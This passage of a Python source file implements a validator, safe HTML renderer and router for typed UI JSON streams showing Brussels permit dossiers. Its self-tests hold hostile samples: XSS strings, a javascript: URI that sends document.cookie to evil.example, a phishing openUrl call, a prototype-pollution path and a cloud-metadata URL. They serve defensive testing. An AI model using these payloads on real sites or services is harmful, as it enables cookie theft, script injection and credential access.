#!/usr/bin/env python3
"""a2ui_permit_server.py — Typed A2UI 1.0 Permit Surface Validator, Safe Renderer & Edge/Cloud Router.

Pure Python 3.11+ standard library (zero external dependencies).
Implements a fail-closed A2UI 1.0 declarative surface boundary for
`cymbal-public-treasury` municipal permit dossiers so agents emit strictly typed
JSON envelopes instead of raw HTML/JavaScript.

Features:
  - A2UI 1.0 wire envelope builder (`createSurface`, `updateComponents`,
    `updateDataModel`, `callRendererFunction`) using v1.0 `@`-prefixed metadata
    (`@catalogId`, `@path`, `@call`, `@accessibility`).
  - Fail-closed validator blocking unknown components (`Iframe`, `RawHtml`),
    XSS payloads, `javascript:` URLs, prototype-pollution `@path` segments,
    and rogue agent RPCs violating `allowedCallers` / `requiresUserActivation`.
  - Deterministic local-edge (LiteRT-LM on Debian/Chromebook/Pi arm64) vs.
    `europe-west1` Cloud Run escalation router.
  - Zero-JS, CSP-locked static HTML renderer + built-in `--serve` previewer.

Usage:
  python3 a2ui_permit_server.py --self-test
  python3 a2ui_permit_server.py --dump-fixtures ./a2ui_fixtures
  python3 a2ui_permit_server.py --benchmark --trials 100 --csv-out a2ui-permit-benchmark-2026-12-30.csv
  python3 a2ui_permit_server.py --validate ./a2ui_fixtures/valid_permit_stream.jsonl
  python3 a2ui_permit_server.py --serve --port 8765

Exit codes:
  0 = PASS (all A2UI 1.0 schema, ACL, and XSS invariants verified)
  2 = FAIL (schema violation, unsafe component/URL, or caller ACL breach)
"""

from __future__ import annotations

import argparse
import csv
import dataclasses
import html
import http.server
import json
import math
import pathlib
import re
import statistics
import sys
import tempfile
import time
import urllib.parse
from typing import Any

# =============================================================================
# A2UI 1.0 Catalog Definition & Security Policy
# =============================================================================

CATALOG_ID = "cymbal-public-treasury.permit-catalog.v1"
SURFACE_ID_RE = re.compile(r"^[a-z0-9][a-z0-9._-]{2,63}$")
DOSSIER_REF_RE = re.compile(r"^BXL-2026-\d{4}$")
ALLOWED_DECISIONS = frozenset({"approve", "needs-inspection", "hold"})
ALLOWED_COMPONENTS = frozenset(
    {
        "SurfaceCard",
        "StatusBadge",
        "KeyValueList",
        "StatuteCitation",
        "MetricRow",
        "ActionButton",
    }
)

# WHY: A2UI 1.0 separates agent-callable vs renderer-only host functions.
# Sensitive client actions like `openUrl` require user activation and cannot be
# triggered autonomously by `callRendererFunction` from an untrusted model output.
FUNCTION_CATALOG: dict[str, dict[str, Any]] = {
    "openUrl": {"allowedCallers": "rendererOnly", "requiresUserActivation": True},
    "submitInspectionSlot": {"allowedCallers": "rendererOnly", "requiresUserActivation": True},
    "fetchParcelZoning": {"allowedCallers": "rendererOrAgent", "requiresUserActivation": False},
    "recordAuditView": {"allowedCallers": "agentOnly", "requiresUserActivation": False},
}

UNSAFE_CONTENT_RE = re.compile(
    r"(?i)(<\s*script\b|<\s*iframe\b|javascript\s*:|data\s*:\s*text/html|\bon(?:error|load|click|mouseover)\s*=)"
)
FORBIDDEN_PATH_SEGMENTS = frozenset({"__proto__", "constructor", "prototype", ".."})

# WHY (patch, finding 4): @path writes are allowlisted to the exact data-model
# keys the catalog/template legitimately uses. Anything else (/admin/role,
# encoded __proto__, /dossier/statutes/0 array-index overwrite) is rejected,
# so arbitrary-path write cannot be used as a pollution primitive.
WRITABLE_DATA_PATHS = frozenset(
    {
        "/dossier/ref",
        "/dossier/zone",
        "/dossier/workSummary",
        "/dossier/decision",
        "/dossier/statutes",
        "/dossier/inspectorWindow",
        "/dossier/parcelUrl",
    }
)
# WHY (patch, finding 5): cap nesting and CLI file size so hostile input fails
# closed with a finding instead of RecursionError or unbounded reads.
MAX_NESTING_DEPTH = 64
MAX_FILE_BYTES = 4 * 1024 * 1024


@dataclasses.dataclass(frozen=True)
class ValidationFinding:
    code: str
    message_index: int
    detail: str


@dataclasses.dataclass(frozen=True)
class RoutingDecision:
    lane: str  # "LOCAL_LITERT_LM" | "CLOUD_RUN_EW1"
    target: str
    reason: str
    component_count: int
    statute_count: int
    catalog_count: int


# =============================================================================
# A2UI 1.0 Stream Builder (Split-Flap Slot Tokens, Zero Raw HTML)
# =============================================================================

def build_permit_stream(
    *,
    dossier_ref: str = "BXL-2026-0419",
    applicant_zone: str = "Schaerbeek · Rue Royale Sainte-Marie",
    work_summary: str = "Rear courtyard timber bicycle shelter (14 m2, non-structural)",
    decision: str = "needs-inspection",
    statutory_cite: str = "CoBAT Art. 98 §1 · RRU Titre I",
    inspector_window: str = "Thu 09:00-11:30 CET",
    parcel_url: str = "https://urbanisme.brussels.example/dossiers/BXL-2026-0419",
    extra_statutes: list[str] | None = None,
) -> list[dict[str, Any]]:
    """Build a canonical 4-message A2UI 1.0 JSONL stream for a permit dossier."""
    surface_id = "cymbal-public-treasury.permit-v1"
    statutes = [statutory_cite] + list(extra_statutes or [])

    components: list[dict[str, Any]] = [
        {
            "id": "card-root",
            "type": "SurfaceCard",
            "@catalogId": CATALOG_ID,
            "@accessibility": {
                "role": "region",
                "label": f"Permit dossier {dossier_ref} review card",
            },
            "props": {
                "title": {"@path": "/dossier/ref"},
                "subtitle": {"@path": "/dossier/zone"},
            },
            "children": ["badge-decision", "kv-details", "cite-primary", "btn-parcel"],
        },
        {
            "id": "badge-decision",
            "type": "StatusBadge",
            "@catalogId": CATALOG_ID,
            "props": {"decision": {"@path": "/dossier/decision"}},
        },
        {
            "id": "kv-details",
            "type": "KeyValueList",
            "@catalogId": CATALOG_ID,
            "props": {
                "items": [
                    {"label": "Scope", "value": {"@path": "/dossier/workSummary"}},
                    {"label": "Inspection", "value": {"@path": "/dossier/inspectorWindow"}},
                ]
            },
        },
        {
            "id": "cite-primary",
            "type": "StatuteCitation",
            "@catalogId": CATALOG_ID,
            "props": {"citations": {"@path": "/dossier/statutes"}},
        },
        {
            "id": "btn-parcel",
            "type": "ActionButton",
            "@catalogId": CATALOG_ID,
            "@accessibility": {"role": "button", "label": "Open official parcel map"},
            "props": {
                "label": "Open Parcel Map",
                "onClick": {
                    "@call": "openUrl",
                    "args": {"url": {"@path": "/dossier/parcelUrl"}},
                },
            },
        },
    ]

    return [
        {
            "envelope": "agent_to_renderer",
            "type": "createSurface",
            "surfaceId": surface_id,
            "@catalogId": CATALOG_ID,
            "@accessibility": {"live": "polite", "lang": "en"},
        },
        {
            "envelope": "agent_to_renderer",
            "type": "updateComponents",
            "surfaceId": surface_id,
            "components": components,
        },
        {
            "envelope": "agent_to_renderer",
            "type": "updateDataModel",
            "surfaceId": surface_id,
            "updates": [
                {"@path": "/dossier/ref", "value": dossier_ref},
                {"@path": "/dossier/zone", "value": applicant_zone},
                {"@path": "/dossier/workSummary", "value": work_summary},
                {"@path": "/dossier/decision", "value": decision},
                {"@path": "/dossier/statutes", "value": statutes},
                {"@path": "/dossier/inspectorWindow", "value": inspector_window},
                {"@path": "/dossier/parcelUrl", "value": parcel_url},
            ],
        },
        {
            "envelope": "agent_to_renderer",
            "type": "callRendererFunction",
            "surfaceId": surface_id,
            "@call": "recordAuditView",
            "args": {"dossier_ref": dossier_ref, "region": "europe-west1"},
        },
    ]


# =============================================================================
# Fail-Closed A2UI 1.0 Validator (Zero Untrusted DOM Escape)
# =============================================================================

def _is_safe_https_url(url: Any) -> bool:
    """True only for https URLs with a valid host/port, no userinfo, and no whitespace/backslash.

    Rejects credential-confusion URLs where a decoy host sits in the userinfo
    segment before the real host (for example ``https://trusted`` + ``@evil.example/``),
    protocol-relative //evil.example/ values, backslash host confusion,
    control characters, and out-of-range ports.
    """
    if not isinstance(url, str) or not url:
        return False
    if "\\" in url or any(ord(c) < 0x20 or ord(c) == 0x7F or c.isspace() for c in url):
        return False
    try:
        parts = urllib.parse.urlsplit(url)
        _ = parts.port
    except ValueError:
        return False
    return parts.scheme == "https" and bool(parts.hostname) and parts.username is None and parts.password is None


def _decoded_path_segments(p_val: str) -> list[str]:
    # WHY: iteratively unquote (up to 3 rounds) before splitting on "/" so
    # double-encoded (%255f%255fproto%255f%255f), encoded-slash (%2f__proto__),
    # and whitespace-padded segments cannot bypass FORBIDDEN_PATH_SEGMENTS.
    decoded = p_val
    for _ in range(3):
        nxt = urllib.parse.unquote(decoded)
        if nxt == decoded:
            break
        decoded = nxt
    return [s.strip().lower() for s in decoded.replace("\\", "/").split("/") if s.strip()]


def _has_forbidden_path_chars(p_val: str) -> bool:
    decoded = p_val
    for _ in range(3):
        nxt = urllib.parse.unquote(decoded)
        if nxt == decoded:
            break
        decoded = nxt
    return "\\" in decoded or any(ord(c) < 0x20 or ord(c) == 0x7F for c in decoded)


def _walk_strings_and_paths(
    obj: Any,
    msg_idx: int,
    findings: list[ValidationFinding],
    data_model_values: dict[tuple[str, str], list[Any]],
    surface_id: str,
) -> None:
    # WHY (patch, finding 5): iterative walk with a depth cap. The recursive
    # version raised RecursionError on deeply nested input instead of
    # returning a finding.
    stack: list[tuple[Any, int, bool]] = [(obj, 0, True)]  # (node, depth, is_message_root)
    depth_reported = False
    while stack:
        node, depth, is_root = stack.pop()
        if depth > MAX_NESTING_DEPTH:
            if not depth_reported:
                findings.append(
                    ValidationFinding(
                        "ERR_NESTING_TOO_DEEP",
                        msg_idx,
                        f"Input nested deeper than {MAX_NESTING_DEPTH} levels",
                    )
                )
                depth_reported = True
            continue
        if isinstance(node, str):
            if UNSAFE_CONTENT_RE.search(node):
                findings.append(
                    ValidationFinding(
                        "ERR_UNSAFE_PAYLOAD", msg_idx, f"Unsafe HTML/script/URI pattern in string: {node[:60]!r}"
                    )
                )
        elif isinstance(node, dict):
            if "@path" in node:
                p_val = node["@path"]
                if (
                    not isinstance(p_val, str)
                    or not p_val.startswith("/")
                    or _has_forbidden_path_chars(p_val)
                    or any(s in FORBIDDEN_PATH_SEGMENTS for s in _decoded_path_segments(p_val))
                ):
                    findings.append(
                        ValidationFinding("ERR_UNSAFE_DATA_PATH", msg_idx, f"Rejected data-binding @path: {p_val!r}")
                    )
            if "@call" in node:
                fn_name = node["@call"]
                if not is_root:
                    # WHY: nested @call is a renderer-side binding (e.g. ActionButton
                    # onClick). Reject undeclared and agentOnly functions; rendererOnly
                    # and rendererOrAgent remain valid because the click is activation.
                    # Message-root @call uses the stricter agent-side ACL below.
                    fn_spec = FUNCTION_CATALOG.get(fn_name) if isinstance(fn_name, str) else None
                    if fn_spec is None:
                        findings.append(
                            ValidationFinding(
                                "ERR_INVALID_FUNCTION_CALL", msg_idx, f"Undeclared function {fn_name!r} in @call binding"
                            )
                        )
                    elif fn_spec["allowedCallers"] == "agentOnly":
                        findings.append(
                            ValidationFinding(
                                "ERR_CALLER_ACL_VIOLATION",
                                msg_idx,
                                f"Renderer binding cannot call agentOnly function {fn_name!r}",
                            )
                        )
                # WHY: validate args and URL indirection for BOTH root and nested
                # @call nodes, checking every value ever written to (surfaceId, @path)
                # so a later benign write cannot mask an earlier unsafe URL.
                args = node.get("args")
                if "args" in node and args is not None and not isinstance(args, dict):
                    findings.append(
                        ValidationFinding("ERR_INVALID_FUNCTION_CALL", msg_idx, "@call args must be a JSON object")
                    )
                elif fn_name == "openUrl" and (not isinstance(args, dict) or "url" not in args):
                    findings.append(
                        ValidationFinding("ERR_UNSAFE_URL", msg_idx, "openUrl @call requires an args.url value")
                    )
                elif isinstance(args, dict) and "url" in args:
                    u = args["url"]
                    if isinstance(u, dict) and "@path" in u:
                        p_ref = u["@path"]
                        vals = data_model_values.get((surface_id, p_ref)) if isinstance(p_ref, str) else None
                        if not vals or any(not _is_safe_https_url(v) for v in vals):
                            findings.append(
                                ValidationFinding(
                                    "ERR_UNSAFE_URL",
                                    msg_idx,
                                    f"URL bound via @path {p_ref!r} is missing or not a safe https URL",
                                )
                            )
                    elif not _is_safe_https_url(u):
                        findings.append(
                            ValidationFinding("ERR_UNSAFE_URL", msg_idx, f"Non-HTTPS URL in @call args: {u!r}")
                        )
            for v in node.values():
                stack.append((v, depth + 1, False))
        elif isinstance(node, list):
            for item in node:
                stack.append((item, depth + 1, False))


def validate_a2ui_stream(messages: list[dict[str, Any]]) -> tuple[bool, list[ValidationFinding]]:
    """Validate an A2UI 1.0 JSONL message list fail-closed."""
    findings: list[ValidationFinding] = []
    created_surfaces: set[str] = set()
    has_accessibility = False
    decision_seen: str | None = None
    ref_seen: str | None = None

    if not isinstance(messages, list) or not messages:
        return False, [ValidationFinding("ERR_EMPTY_STREAM", 0, "A2UI stream must be a non-empty list")]

    # WHY: collect every value written per (surfaceId, @path) before walking so
    # @path URL bindings resolve regardless of message order without allowing
    # cross-surface shadowing or last-write-wins masking of earlier unsafe URLs.
    data_model_values: dict[tuple[str, str], list[Any]] = {}
    for msg in messages:
        if isinstance(msg, dict) and msg.get("type") == "updateDataModel":
            msg_sid = msg.get("surfaceId") if isinstance(msg.get("surfaceId"), str) else ""
            updates = msg.get("updates")
            if isinstance(updates, list):
                for upd in updates:
                    if isinstance(upd, dict) and isinstance(upd.get("@path"), str):
                        data_model_values.setdefault((msg_sid, upd["@path"]), []).append(upd.get("value"))

    for idx, msg in enumerate(messages):
        if not isinstance(msg, dict):
            findings.append(ValidationFinding("ERR_MALFORMED_MSG", idx, "Message is not a JSON object"))
            continue

        raw_mtype = msg.get("type")
        raw_sid = msg.get("surfaceId")
        mtype = raw_mtype if isinstance(raw_mtype, str) else ""
        sid = raw_sid if isinstance(raw_sid, str) else ""
        _walk_strings_and_paths(msg, idx, findings, data_model_values, sid)

        if not SURFACE_ID_RE.match(sid):
            findings.append(ValidationFinding("ERR_INVALID_SURFACE_ID", idx, f"Invalid surfaceId: {sid!r}"))

        if mtype == "createSurface":
            created_surfaces.add(sid)
            if isinstance(msg.get("@accessibility"), dict) and msg["@accessibility"].get("live"):
                has_accessibility = True
            cat = str(msg.get("@catalogId") or "")
            if cat != CATALOG_ID:
                findings.append(ValidationFinding("ERR_UNTRUSTED_CATALOG", idx, f"Unknown @catalogId: {cat!r}"))

        elif mtype == "updateComponents":
            if sid not in created_surfaces:
                findings.append(ValidationFinding("ERR_UNCREATED_SURFACE", idx, f"Surface {sid!r} updated before createSurface"))
            comps = msg.get("components")
            if not isinstance(comps, list) or not comps:
                findings.append(ValidationFinding("ERR_EMPTY_COMPONENTS", idx, "components must be a non-empty list"))
                continue
            for comp in comps:
                # WHY (patch, finding 5): a non-dict component used to raise
                # AttributeError on comp.get; fail closed with a finding.
                if not isinstance(comp, dict):
                    findings.append(
                        ValidationFinding("ERR_MALFORMED_COMPONENT", idx, "Component is not a JSON object")
                    )
                    continue
                ctype = str(comp.get("type") or "")
                # WHY: Strict allowlist blocks agents from emitting raw HTML/iframe/script nodes.
                if ctype not in ALLOWED_COMPONENTS:
                    findings.append(
                        ValidationFinding("ERR_UNKNOWN_COMPONENT", idx, f"Disallowed component type: {ctype!r}")
                    )
                if ctype == "SurfaceCard" and isinstance(comp.get("@accessibility"), dict):
                    if comp["@accessibility"].get("label"):
                        has_accessibility = True

        elif mtype == "updateDataModel":
            if sid not in created_surfaces:
                findings.append(ValidationFinding("ERR_UNCREATED_SURFACE", idx, f"Surface {sid!r} data updated before createSurface"))
            updates = msg.get("updates")
            # WHY (patch, finding 5): non-list updates / non-dict update used
            # to raise AttributeError; fail closed with a finding instead.
            if not isinstance(updates, list):
                findings.append(
                    ValidationFinding("ERR_MALFORMED_UPDATES", idx, "updates must be a list of JSON objects")
                )
                continue
            for upd in updates:
                if not isinstance(upd, dict):
                    findings.append(
                        ValidationFinding("ERR_MALFORMED_UPDATE", idx, "Update is not a JSON object")
                    )
                    continue
                p = upd.get("@path")
                val = upd.get("value")
                # WHY (patch, finding 4): only allowlisted data paths may be
                # written; /admin/role, encoded-proto and array-index paths
                # are rejected here even if they pass the segment check.
                if not isinstance(p, str) or p not in WRITABLE_DATA_PATHS:
                    findings.append(
                        ValidationFinding("ERR_UNSAFE_DATA_PATH", idx, f"Rejected non-allowlisted write @path: {p!r}")
                    )
                    continue
                # WHY (patch, finding 5): value types are part of the typed
                # boundary; a string statutes value would otherwise be
                # iterated character-by-character by the renderer.
                if p == "/dossier/statutes":
                    if not isinstance(val, list) or not all(isinstance(s, str) for s in val):
                        findings.append(
                            ValidationFinding(
                                "ERR_MALFORMED_UPDATE", idx, "/dossier/statutes must be a list of strings"
                            )
                        )
                        continue
                elif not isinstance(val, str):
                    findings.append(
                        ValidationFinding("ERR_MALFORMED_UPDATE", idx, f"{p} must be a string")
                    )
                    continue
                if p == "/dossier/decision":
                    decision_seen = str(val)
                    if decision_seen not in ALLOWED_DECISIONS:
                        findings.append(
                            ValidationFinding("ERR_INVALID_DECISION", idx, f"Decision {decision_seen!r} not in {sorted(ALLOWED_DECISIONS)}")
                        )
                elif p == "/dossier/ref":
                    ref_seen = str(val)
                    if not DOSSIER_REF_RE.match(ref_seen):
                        findings.append(
                            ValidationFinding("ERR_INVALID_DOSSIER_REF", idx, f"Dossier ref {ref_seen!r} fails ^BXL-2026-\\d{{4}}$")
                        )
                elif p == "/dossier/parcelUrl":
                    # WHY (patch, finding 2): https alone is not enough;
                    # reject userinfo credential-confusion URLs too.
                    if not _is_safe_https_url(val):
                        findings.append(
                            ValidationFinding("ERR_UNSAFE_URL", idx, f"parcelUrl must be a safe https:// URL (got {val!r})")
                        )

        elif mtype == "callRendererFunction":
            raw_fn = msg.get("@call")
            fn_name = raw_fn if isinstance(raw_fn, str) else ""
            fn_spec = FUNCTION_CATALOG.get(fn_name)
            if not fn_spec:
                findings.append(
                    ValidationFinding("ERR_INVALID_FUNCTION_CALL", idx, f"Undeclared function {fn_name!r}")
                )
            else:
                # WHY: Enforce A2UI 1.0 allowedCallers + requiresUserActivation so an agent
                # cannot fire openUrl or submitInspectionSlot autonomously without a click.
                if fn_spec["allowedCallers"] == "rendererOnly":
                    findings.append(
                        ValidationFinding(
                            "ERR_CALLER_ACL_VIOLATION",
                            idx,
                            f"Agent cannot call rendererOnly function {fn_name!r}",
                        )
                    )
                if fn_spec["requiresUserActivation"]:
                    findings.append(
                        ValidationFinding(
                            "ERR_USER_ACTIVATION_REQUIRED",
                            idx,
                            f"Function {fn_name!r} requires explicit user activation",
                        )
                    )

        elif mtype == "deleteSurface":
            created_surfaces.discard(sid)
        else:
            findings.append(ValidationFinding("ERR_UNKNOWN_MSG_TYPE", idx, f"Unknown A2UI 1.0 type: {mtype!r}"))

    if not has_accessibility:
        findings.append(
            ValidationFinding("ERR_MISSING_ACCESSIBILITY", 0, "A2UI 1.0 surface missing required @accessibility metadata")
        )
    if decision_seen is None or ref_seen is None:
        findings.append(
            ValidationFinding("ERR_MISSING_REQUIRED_DATA", 0, "Surface missing /dossier/ref or /dossier/decision")
        )

    return len(findings) == 0, findings


# =============================================================================
# Deterministic Local-Edge (LiteRT-LM) vs. europe-west1 Cloud Run Router
# =============================================================================

def route_surface_request(
    *,
    component_count: int,
    statute_count: int,
    catalog_count: int = 1,
    local_validation_retries: int = 0,
) -> RoutingDecision:
    """Route simple permit surfaces to local LiteRT-LM; escalate complex/failing schemas to ew1."""
    # WHY: Local 35B MoE / Gemma 4 handles single-catalog permit cards offline on Debian/Pi arm64,
    # while cross-statute joins, multi-catalog surfaces, or any schema retry escalate to Cloud Run (ew1).
    if local_validation_retries > 0:
        return RoutingDecision(
            lane="CLOUD_RUN_EW1",
            target="https://a2ui-permit-gateway-ew1.run.app/v1/surfaces",
            reason=f"local_schema_retry_exhausted ({local_validation_retries})",
            component_count=component_count,
            statute_count=statute_count,
            catalog_count=catalog_count,
        )
    if catalog_count > 1 or statute_count > 2 or component_count > 6:
        return RoutingDecision(
            lane="CLOUD_RUN_EW1",
            target="https://a2ui-permit-gateway-ew1.run.app/v1/surfaces",
            reason=f"schema_complexity_escalated (components={component_count}, statutes={statute_count}, catalogs={catalog_count})",
            component_count=component_count,
            statute_count=statute_count,
            catalog_count=catalog_count,
        )
    return RoutingDecision(
        lane="LOCAL_LITERT_LM",
        target="http://127.0.0.1:9379/v1/a2ui",
        reason="bounded_single_catalog_permit_card",
        component_count=component_count,
        statute_count=statute_count,
        catalog_count=catalog_count,
    )


# =============================================================================
# Safe Static HTML Renderer (Zero innerHTML, Zero Agent JS, Strict CSP)
# =============================================================================

def render_safe_html(messages: list[dict[str, Any]]) -> str:
    """Render a validated A2UI 1.0 stream into static, escaped HTML (split-flap aesthetic)."""
    ok, findings = validate_a2ui_stream(messages)
    if not ok:
        raise ValueError(f"Refusing to render invalid A2UI stream: {findings[0].code}: {findings[0].detail}")

    data: dict[str, Any] = {}
    for msg in messages:
        if msg.get("type") == "updateDataModel":
            for upd in msg.get("updates", []):
                data[str(upd["@path"])] = upd["value"]

    ref = html.escape(str(data.get("/dossier/ref", "")))
    zone = html.escape(str(data.get("/dossier/zone", "")))
    scope = html.escape(str(data.get("/dossier/workSummary", "")))
    decision = html.escape(str(data.get("/dossier/decision", "")))
    window = html.escape(str(data.get("/dossier/inspectorWindow", "")))
    parcel_url = html.escape(str(data.get("/dossier/parcelUrl", "")), quote=True)
    statutes = data.get("/dossier/statutes") or []
    statutes_html = "".join(f"<li><code>{html.escape(str(s))}</code></li>" for s in statutes)

    badge_colors = {
        "approve": ("#065f46", "#d1fae5"),
        "needs-inspection": ("#92400e", "#fef3c7"),
        "hold": ("#991b1b", "#fee2e2"),
    }
    fg, bg = badge_colors.get(decision, ("#1e293b", "#e2e8f0"))

    return f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline';" />
  <title>A2UI 1.0 Permit Surface — {ref}</title>
  <style>
    body {{ font-family: system-ui, sans-serif; background: #f8f5ef; color: #1c1917; padding: 24px; }}
    .board {{ max-width: 620px; margin: 0 auto; background: #fffdf9; border: 2px solid #1e293b; border-radius: 12px; padding: 20px; box-shadow: 5px 5px 0 #1e293b; }}
    .eyebrow {{ font-family: ui-monospace, monospace; font-size: 12px; color: #475569; letter-spacing: .08em; }}
    .badge {{ display: inline-block; padding: 4px 10px; border-radius: 999px; font-weight: 700; font-size: 12px; color: {fg}; background: {bg}; border: 1px solid {fg}; text-transform: uppercase; }}
    dl {{ display: grid; grid-template-columns: 120px 1fr; gap: 8px 12px; }}
    dt {{ font-weight: 700; color: #475569; }}
    dd {{ margin: 0; }}
    .btn {{ display: inline-block; margin-top: 12px; padding: 8px 14px; background: #1e293b; color: #fff; text-decoration: none; border-radius: 6px; font-weight: 600; }}
  </style>
</head>
<body>
  <section class="board" role="region" aria-label="Permit dossier {ref} review card">
    <div class="eyebrow">A2UI 1.0 · {html.escape(CATALOG_ID)}</div>
    <h1>{ref} <span class="badge">{decision}</span></h1>
    <p>{zone}</p>
    <dl>
      <dt>Scope</dt><dd>{scope}</dd>
      <dt>Inspection</dt><dd>{window}</dd>
    </dl>
    <ul>{statutes_html}</ul>
    <a class="btn" href="{parcel_url}" rel="noopener noreferrer">Open Parcel Map</a>
  </section>
</body>
</html>
"""


def _equivalent_raw_html_payload(statute_count: int) -> str:
    """Synthetic baseline of an equivalent raw-HTML+inline-CSS+JS agent output (for size comparison)."""
    rows = "\n".join(
        f"  <li class='cite-item' data-idx='{i}'>CoBAT Art. {98 + i} &sect;1 &mdash; Municipal review clause {i}</li>"
        for i in range(statute_count)
    )
    return (
        "<div class='permit-wrapper' style='border:2px solid #1e293b;padding:20px;border-radius:12px;"
        "background:#fffdf9;font-family:Inter,sans-serif;box-shadow:5px 5px 0 #1e293b'>\n"
        "  <style>.permit-wrapper h2{margin:0 0 8px}.badge{padding:4px 10px;border-radius:12px;background:#fef3c7}</style>\n"
        "  <header><h2>BXL-2026-0419</h2><span class='badge'>NEEDS-INSPECTION</span></header>\n"
        "  <p>Schaerbeek &middot; Rue Royale Sainte-Marie</p>\n"
        "  <div class='scope'>Rear courtyard timber bicycle shelter (14 m2, non-structural)</div>\n"
        "  <div class='slot'>Inspection Window: Thu 09:00-11:30 CET</div>\n"
        f"  <ul class='statutes'>\n{rows}\n  </ul>\n"
        "  <button onclick=\"window.open('https://urbanisme.brussels.example/dossiers/BXL-2026-0419')\">Open Parcel Map</button>\n"
        "  <script>document.querySelectorAll('.cite-item').forEach(el => el.dataset.ready='1');</script>\n"
        "</div>\n"
    )


# =============================================================================
# Built-In Self-Test (26 Adversarial & Functional Checks) + Benchmark
# =============================================================================

def _adversarial_streams() -> dict[str, tuple[list[dict[str, Any]], str]]:
    """Build 8 named adversarial A2UI payloads paired with expected rejection code."""
    out: dict[str, tuple[list[dict[str, Any]], str]] = {}

    # 1. Raw HTML/script injection inside data model
    s1 = build_permit_stream(work_summary="Balcony <script>alert(1)</script>")
    out["xss_script_in_data"] = (s1, "ERR_UNSAFE_PAYLOAD")

    # 2. Disallowed Iframe component
    s2 = build_permit_stream()
    s2[1]["components"].append({"id": "bad-frame", "type": "Iframe", "@catalogId": CATALOG_ID, "props": {}})
    out["disallowed_iframe_component"] = (s2, "ERR_UNKNOWN_COMPONENT")

    # 3. javascript: URI smuggling in parcelUrl
    s3 = build_permit_stream(parcel_url="javascript:fetch('https://evil.example/?c='+document.cookie)")
    out["javascript_uri_smuggle"] = (s3, "ERR_UNSAFE_PAYLOAD")

    # 4. Agent invoking rendererOnly openUrl without user activation
    s4 = build_permit_stream()
    s4.append(
        {
            "envelope": "agent_to_renderer",
            "type": "callRendererFunction",
            "surfaceId": "cymbal-public-treasury.permit-v1",
            "@call": "openUrl",
            "args": {"url": "https://phish.example/login"},
        }
    )
    out["rogue_agent_openurl_rpc"] = (s4, "ERR_CALLER_ACL_VIOLATION")

    # 5. Prototype pollution via @path
    s5 = build_permit_stream()
    s5[2]["updates"].append({"@path": "/__proto__/isAdmin", "value": True})
    out["proto_pollution_path"] = (s5, "ERR_UNSAFE_DATA_PATH")

    # 6. Invalid enum decision hallucinated by local model
    s6 = build_permit_stream(decision="probably-fine")
    out["invalid_decision_enum"] = (s6, "ERR_INVALID_DECISION")

    # 7. Missing @accessibility metadata
    s7 = build_permit_stream()
    del s7[0]["@accessibility"]
    del s7[1]["components"][0]["@accessibility"]
    out["missing_accessibility"] = (s7, "ERR_MISSING_ACCESSIBILITY")

    # 8. Event handler XSS inside citation
    s8 = build_permit_stream(statutory_cite="CoBAT <img src=x onerror=alert(1)>")
    out["inline_onerror_event"] = (s8, "ERR_UNSAFE_PAYLOAD")

    return out


def run_self_test() -> dict[str, Any]:
    checks: list[dict[str, Any]] = []

    def _rec(name: str, ok: bool, detail: str) -> None:
        checks.append({"check": name, "passed": bool(ok), "detail": detail})

    # Check 1: Valid canonical stream passes
    valid = build_permit_stream()
    ok_v, f_v = validate_a2ui_stream(valid)
    _rec("valid_canonical_a2ui_stream", ok_v and len(f_v) == 0, f"messages={len(valid)} findings={len(f_v)}")

    # Checks 2-9: All 8 adversarial attacks rejected fail-closed
    for name, (bad_stream, expected_code) in _adversarial_streams().items():
        ok_b, f_b = validate_a2ui_stream(bad_stream)
        codes = [x.code for x in f_b]
        _rec(f"adversarial_{name}", (not ok_b) and (expected_code in codes), f"codes={codes}")

    # Check 10: Simple 1-statute card routes to local LiteRT-LM
    r_local = route_surface_request(component_count=5, statute_count=1, catalog_count=1)
    _rec("route_simple_to_local_litert", r_local.lane == "LOCAL_LITERT_LM", r_local.reason)

    # Check 11: Multi-statute cross-join escalates to europe-west1 Cloud Run
    r_cloud = route_surface_request(component_count=5, statute_count=4, catalog_count=1)
    _rec("route_multi_statute_to_ew1", r_cloud.lane == "CLOUD_RUN_EW1", r_cloud.reason)

    # Check 12: Local schema retry escalates immediately to Cloud Run
    r_retry = route_surface_request(component_count=4, statute_count=1, catalog_count=1, local_validation_retries=1)
    _rec("route_retry_fallback_to_ew1", r_retry.lane == "CLOUD_RUN_EW1", r_retry.reason)

    # Check 13: Safe static HTML renderer emits CSP header & escapes characters cleanly
    rendered = render_safe_html(valid)
    _rec(
        "safe_html_renderer_csp_and_content",
        "Content-Security-Policy" in rendered and "BXL-2026-0419" in rendered and "<script>" not in rendered,
        f"html_bytes={len(rendered.encode('utf-8'))}",
    )

    # Check 14: Renderer refuses to render any invalid stream
    refused = False
    try:
        render_safe_html(_adversarial_streams()["xss_script_in_data"][0])
    except ValueError:
        refused = True
    _rec("renderer_refuses_invalid_stream", refused, "raised ValueError")

    # Checks 15-22: mutation-probe regressions (2026-12-31 review, findings 1-5).
    # Each hostile stream must be rejected fail-closed with the named code.
    def _mutated(mutate: Any) -> tuple[bool, list[str]]:
        stream = json.loads(json.dumps(build_permit_stream()))
        mutate(stream)
        ok_m, f_m = validate_a2ui_stream(stream)
        return ok_m, [x.code for x in f_m]

    # Check 15 (finding 1): ActionButton bound to undeclared @call function
    ok15, codes15 = _mutated(
        lambda s: s[1]["components"][4]["props"].__setitem__(
            "onClick", {"@call": "deleteEverything", "args": {"url": "https://evil.example/"}}
        )
    )
    _rec("button_call_undeclared_function", (not ok15) and "ERR_INVALID_FUNCTION_CALL" in codes15, f"codes={codes15}")

    # Check 16 (finding 1): ActionButton bound to agentOnly function.
    # (rendererOnly bindings such as openUrl/submitInspectionSlot stay valid:
    # the click is the user activation.)
    ok16, codes16 = _mutated(
        lambda s: s[1]["components"][4]["props"].__setitem__("onClick", {"@call": "recordAuditView", "args": {}})
    )
    _rec("button_call_agentonly_function", (not ok16) and "ERR_CALLER_ACL_VIOLATION" in codes16, f"codes={codes16}")

    # Check 17 (finding 2): openUrl URL bound via @path to an unchecked field
    # holding an http metadata URL (and protocol-relative variant) is resolved
    # and rejected.
    def _path_url(value: str) -> Any:
        def mutate(s: Any) -> None:
            s[2]["updates"][1]["value"] = value  # /dossier/zone
            s[1]["components"][4]["props"]["onClick"]["args"]["url"] = {"@path": "/dossier/zone"}

        return mutate

    ok17a, codes17a = _mutated(_path_url("http://169.254.169.254/latest/meta-data/"))
